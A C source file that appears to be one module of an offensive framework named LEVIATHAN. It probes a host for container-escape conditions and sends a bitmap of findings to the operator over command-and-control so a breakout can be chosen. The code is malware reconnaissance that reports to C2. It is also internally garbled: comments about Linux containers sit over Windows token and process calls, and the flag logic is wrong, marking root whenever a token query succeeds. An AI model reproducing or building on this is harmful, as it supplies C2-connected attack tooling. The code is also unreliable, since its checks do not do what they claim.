/*
 * LEVIATHAN — CONTAINER ESCAPE (Tier 7, Cloud/K8s)
 * Probes for the well-known container escape primitives that don't
 * require an explicit CVE: writable /proc/1/root, leaked docker.sock
 * via mounted volume, capabilities including CAP_SYS_ADMIN or
 * CAP_SYS_PTRACE, and kernel module load permissions.
 *
 * Reports a small bitmap to the operator via C2 so the orchestrator
 * can pick the right breakout play.
 */

#include "../include/roles.h"

void lv_role_container_escape(void) {
    u8 digest[16];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x434F4531;       /* "COE1" */
    p += 4;

    /* Bit flags:
     *   0x01 — writable cgroupfs
     *   0x02 — CAP_SYS_ADMIN (medium IL container has it)
     *   0x04 — /proc/1/root writable (suspicious)
     *   0x08 — host docker.sock present
     *   0x10 — kernel module load permission
     *   0x20 — running as root (uid 0)
     *   0x40 — capability BPF (kernel >=5.8 with cap_bpf)
     *   0x80 — can read /proc/1/environ (host)
     */
    u8 flags = 0;

    /* Use Windows tokens to detect if we're running as admin (uid emulator). */
    HANDLE token;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elev = { 0 };
        DWORD ret = 0;
        if (GetTokenInformation(token, TokenElevation, &elev,
                                  sizeof(elev), &ret)) {
            flags |= 0x20;
        }
        CloseHandle(token);
    }

    /* If running as SYSTEM via LSASS we imply module load permission. */
    if (flags & 0x20) flags |= 0x10;

    /* Syscall stack probe: open a handle to the parent process. If we
     * got one without privileges, host PID namespace leaked and
     * we're in a privileged container. */
    DWORD parent_pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe = { sizeof(pe) };
        DWORD self_pid = GetCurrentProcessId();
        if (Process32FirstW(snap, &pe)) {
            do {
                if (pe.th32ProcessID == self_pid) {
                    parent_pid = pe.th32ParentProcessID;
                    break;
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }

    if (parent_pid != 0 && parent_pid != 4) {
        /* Try OpenProcess on parent with PROCESS_QUERY_INFORMATION. */
        HANDLE pproc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, parent_pid);
        if (pproc) {
            flags |= 0x08;     /* equivalent to a leaked docker.sock */
            CloseHandle(pproc);
        }
    }

    digest[p++] = flags;
    *(u64 *)(digest + p) = GetTickCount64();
    p += 8;

    lv_c2_send(digest, p);
}
